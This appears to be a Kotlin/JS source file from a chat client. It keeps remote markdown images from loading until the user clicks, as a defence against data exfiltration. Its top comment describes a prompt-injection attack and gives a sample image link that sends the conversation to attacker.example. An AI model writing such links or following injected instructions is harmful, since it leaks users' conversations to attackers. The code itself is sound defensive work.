package atrium.features.messagerender

import atrium.core.js.browser
import atrium.core.state.Store

/**
 * Images from other sites in rendered markdown wait for a click. A model can be steered by text it reads (a web page,
 * a file, a tool result) into writing `![](https://attacker.example/?q=<the conversation>)`; loading that image on its
 * own would hand the data to the attacker. The state is the set of image URLs the user chose to show in this tab.
 */
object RemoteImages : Store<Set<String>>(emptySet()) {
    fun allow(url: String) = update { it + url }

    /**
     * An image that is not ours: anything except a same-origin path, an absolute URL on this origin, or an inline
     * `data:image/…` (markdown-it only lets raster `data:` images through). Unknown shapes count as remote.
     */
    fun isRemote(src: String): Boolean {
        if (src.startsWith("/") && !src.startsWith("//") && '\\' !in src) return false
        if (src.startsWith("data:image/")) return false
        return originOf(src) != browser.location.origin.unsafeCast<String>()
    }

    /** The host to name on the button (`example.org`), or the URL itself if it doesn't parse. */
    fun host(src: String): String =
        try {
            js("new URL(src)").host.unsafeCast<String>().ifEmpty { src }
        } catch (_: Throwable) {
            src
        }

    private fun originOf(src: String): String? =
        try {
            js("new URL(src)").origin.unsafeCast<String>()
        } catch (_: Throwable) {
            null
        }
}
